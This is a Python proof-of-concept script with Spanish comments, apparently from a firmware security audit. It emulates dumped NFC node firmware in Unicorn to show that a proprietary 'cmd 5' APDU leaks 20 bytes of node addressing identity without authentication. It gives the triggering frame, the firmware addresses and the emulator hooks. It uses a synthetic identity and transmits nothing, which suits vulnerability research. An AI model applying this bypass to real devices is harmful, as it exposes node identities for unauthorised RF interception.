#!/usr/bin/env python3
# PoC educativa F-13 — Fuga de identidad de nodo por NFC sin autenticar (comando propietario `cmd 5`)
#
# Qué demuestra (en EMULACIÓN con Unicorn, sin hardware ni radio):
#   El comando propietario `cmd 5` del emulador Type-4 (`nfc_t4t_session_loop`, 0x18C4) copia
#   20 bytes desde g_nfc_tag_identity (0x200029EA = g_node_radio_ids+2) a la respuesta NFC y los
#   emite SIN pasar por el challenge-response AES. Esos 20 B son el DIRECCIONAMIENTO del nodo
#   (sincronismo + Wakeup ID + bytes de nodo + RFID), suficiente para enganchar el downlink RF.
#
# Cómo: se dribla la máquina de estados REAL desde sesión fría (a1[4]=0 -> 3 -> 4). En el estado 4,
#   con el flag de puerta `byte_20003C4B` (= v6+3) en 0 y una trama cuyo byte Lc == 5 (y que NO es
#   un SELECT), el firmware entra en la rama de `cmd 5` -> memcpy de 20 B de identidad -> TX.
#   En hardware real ese flag se baja encadenando operaciones T4T estándar (READ/UPDATE de la
#   plantilla NDEF); aquí se parte de flag=0 (el estado que esa cadena produce) para aislar la fuga.
#
# Seguridad de la PoC: la identidad se PLANTA con un marcador SINTÉTICO (no es una identidad real
#   de ninguna unidad), no se transmite nada por radio y requiere TUS PROPIOS volcados autorizados.
#
# Uso:  coloca flash_original.bin (@0x0), rom_original.bin (@0x10000000) y ram_original.bin
#       (@0x20000000) en el directorio de trabajo y ejecuta:  python3 nfc_f13_poc.py
import struct
from unicorn import *
from unicorn.arm_const import *

flash = open("flash_original.bin", "rb").read()
rom   = open("rom_original.bin",   "rb").read()
ram0  = open("ram_original.bin",   "rb").read()

uc = Uc(UC_ARCH_ARM, UC_MODE_THUMB)
def mmap(a, sz):
    sz = (sz + 0xfff) & ~0xfff
    uc.mem_map(a, sz); return sz
mmap(0x0, len(flash));         uc.mem_write(0x0, flash)
mmap(0x10000000, len(rom));    uc.mem_write(0x10000000, rom)
mmap(0x11000000, 0x4000)                               # GPRAM / CACHE
mmap(0x20000000, len(ram0));   uc.mem_write(0x20000000, ram0)
PERI = set()

# ---- direcciones (del IDB) ----
F_LOOP = 0x18c4                 # nfc_t4t_session_loop
POLL   = 0xb0e4                 # nfc_rx_poll_read_pkt(a1, buf)
TX     = 0xcc54                 # app_ssi1_tx_load_start_wait(a1, buf, len)  <- emite la respuesta de cmd5
DISPATCH = 0x2980               # nfc_cmd_dispatch_aes_auth  (NO debe ejecutarse pre-auth)
STATE3 = 0xb170                 # app_rx_ctx_wait_ssi_reg7_or_timeout
# funciones de entorno a NOP (igual que en nfc_f09_poc, SIN 0xcc54 que ahora hookeamos como TX)
STUBS_NOP = [0x6e2c, 0xaf7c, 0xcb80, 0xbf04, 0xa79c, 0xcfe4, 0xc43c, 0x9b60, 0xb5f0, 0xd684]

A1   = 0x20000800
CTX  = 0x20003c48               # g_nfc_session_ctx (v6)
CTX_AUTH = CTX + 2              # 0x20003C4A  flag de estado de auth
GATE_FLAG = CTX + 3             # 0x20003C4B  byte_20003C4B  (puerta de cmd5: debe ser 0)
POLLBUF  = 0x20003ca3           # dword_1DBC  (= v6 + 0x5B)  donde aterriza la APDU
IDENT    = 0x200029ea           # g_nfc_tag_identity  (off_1E2C)  -> fuente de los 20 B
IDENT_LEN = 0x14                # 20 bytes
GATE_NFC = 0x20002b95           # off_1E30 (modo NFC)

# identidad SINTÉTICA plantada (20 B, claramente no-real)
SYNTH = b"SYNTHETIC-NODE-ID-20"
assert len(SYNTH) == IDENT_LEN
uc.mem_write(IDENT, SYNTH)
uc.mem_write(GATE_NFC, b"\x01")                 # NFC habilitado (no estrictamente necesario para cmd5)
uc.mem_write(CTX, b"\x00" * 0x100)              # ctx a cero -> GATE_FLAG (v6+3) = 0  (precondición de cmd5)
uc.mem_write(A1, b"\x00" * 0x20)
uc.mem_write(A1 + 4, b"\x00")                   # a1[4] = 0  -> sesión fría (camina 0->3->4)

# cola de APDUs. layout en el buffer: [0]=framing/CLA(v6+0x5B), [1]=CLA2, [2]=INS, [3]=P1, [4]=P2, [5]=Lc, [6..]=data
def apdu(b0, cla, ins, p1, p2, lc, data=b""):
    return bytes([b0, cla, ins, p1, p2, lc]) + data
Q = [
  # CLA(b0)=2 (en {2,3}); INS=0x00 (NO es SELECT 0xA4); Lc = 5  -> dispara `cmd 5`
  ("CMD5", apdu(0x02, 0x00, 0x00, 0x00, 0x00, 0x05)),
]

events = []; auth_writes = []; tx_log = []; dispatch_hit = []
def ret(lr=None):
    if lr is None: lr = uc.reg_read(UC_ARM_REG_LR)
    uc.reg_write(UC_ARM_REG_PC, lr | 1)

poll_i = [0]
def hook_code(uc, addr, size, ud):
    if addr == POLL:
        buf = uc.reg_read(UC_ARM_REG_R1)
        if poll_i[0] < len(Q):
            name, data = Q[poll_i[0]]; poll_i[0] += 1
            uc.mem_write(buf, data)
            events.append(("POLL->%s" % name,
                           "buf=%#x len=%d gate(v6+3)=%d auth(v6+2)=%d"
                           % (buf, len(data), uc.mem_read(GATE_FLAG, 1)[0], uc.mem_read(CTX_AUTH, 1)[0])))
            uc.reg_write(UC_ARM_REG_R0, len(data)); ret()
        else:
            events.append(("POLL-vacio", "stop")); uc.emu_stop()
        return
    if addr == TX:
        a1 = uc.reg_read(UC_ARM_REG_R0); buf = uc.reg_read(UC_ARM_REG_R1); ln = uc.reg_read(UC_ARM_REG_R2)
        ln = ln & 0xff
        try: data = bytes(uc.mem_read(buf, ln if 0 < ln <= 64 else 1))
        except: data = b""
        tx_log.append((buf, ln, data))
        events.append(("TX(respuesta)",
                       "buf=%#x len=%d auth(v6+2)=%d" % (buf, ln, uc.mem_read(CTX_AUTH, 1)[0])))
        uc.reg_write(UC_ARM_REG_R0, 0); ret(); return
    if addr == DISPATCH:
        dispatch_hit.append(1)
        events.append(("!!! AUTH DISPATCH", "pc=%#x (NO deberia ocurrir pre-auth)" % addr))
        uc.reg_write(UC_ARM_REG_R0, 0); ret(); return
    if addr == STATE3:
        a1 = uc.reg_read(UC_ARM_REG_R0)
        uc.mem_write(a1 + 1, b"\x0c")           # a1[1]=12 -> activacion ISO14443 completa (3->4)
        events.append(("STATE3 activacion", "a1[1]<-12 (3->4)")); ret(); return
    if addr in STUBS_NOP:
        uc.reg_write(UC_ARM_REG_R0, 0); ret(); return

def hook_authwrite(uc, access, addr, size, value, ud):
    if addr <= CTX_AUTH < addr + size:
        auth_writes.append((uc.reg_read(UC_ARM_REG_PC), value))
        events.append(("!! WRITE v6+2(auth)", "pc=%#x value=%#x" % (uc.reg_read(UC_ARM_REG_PC), value)))

def hook_unmapped(uc, access, addr, size, value, ud):
    page = addr & ~0xfff
    if page not in PERI:
        PERI.add(page)
        try: uc.mem_map(page, 0x1000)
        except: pass
    return True

uc.hook_add(UC_HOOK_CODE, hook_code)
uc.hook_add(UC_HOOK_MEM_WRITE, hook_authwrite, begin=CTX_AUTH, end=CTX_AUTH)
uc.hook_add(UC_HOOK_MEM_READ_UNMAPPED | UC_HOOK_MEM_WRITE_UNMAPPED | UC_HOOK_MEM_FETCH_UNMAPPED, hook_unmapped)

uc.reg_write(UC_ARM_REG_SP, 0x20004c00)
uc.reg_write(UC_ARM_REG_LR, 0xfffffff1)
uc.reg_write(UC_ARM_REG_R0, A1)
for r in (UC_ARM_REG_R1, UC_ARM_REG_R2, UC_ARM_REG_R3): uc.reg_write(r, 0)

print("inicial: gate(v6+3 @0x20003C4B)=%d  auth(v6+2)=%d  identidad@0x200029EA=%r"
      % (uc.mem_read(GATE_FLAG, 1)[0], uc.mem_read(CTX_AUTH, 1)[0], bytes(uc.mem_read(IDENT, IDENT_LEN))))
print("=" * 72)
try:
    uc.emu_start(F_LOOP | 1, 0, count=2_000_000)
except UcError as e:
    print("UcError:", e, "pc=%#x" % uc.reg_read(UC_ARM_REG_PC))

print("=" * 72)
for tag, msg in events:
    print("  %-22s %s" % (tag, msg))
print("=" * 72)
print("RESULT:")
print("  escrituras al flag de auth (v6+2) durante la sesion:", auth_writes if auth_writes else "NINGUNA")
leak = [t for t in tx_log if SYNTH in t[2]]
if leak:
    for buf, ln, data in leak:
        off = data.find(SYNTH)
        print("  >>> FUGA CONFIRMADA: TX de %d B desde %#x; identidad (20 B) en offset %d = %r"
              % (ln, buf, off, SYNTH))
    print("  >>> auth(v6+2) = 0 en el momento de la fuga (NUNCA se autenticó)"
          if not auth_writes else "  >>> hubo auth")
else:
    print("  no se observó TX de la identidad")
print("  nfc_cmd_dispatch_aes_auth ejecutado?:",
      "SI (fallo)" if dispatch_hit else "NO -> ningun codigo de autenticacion corrio")
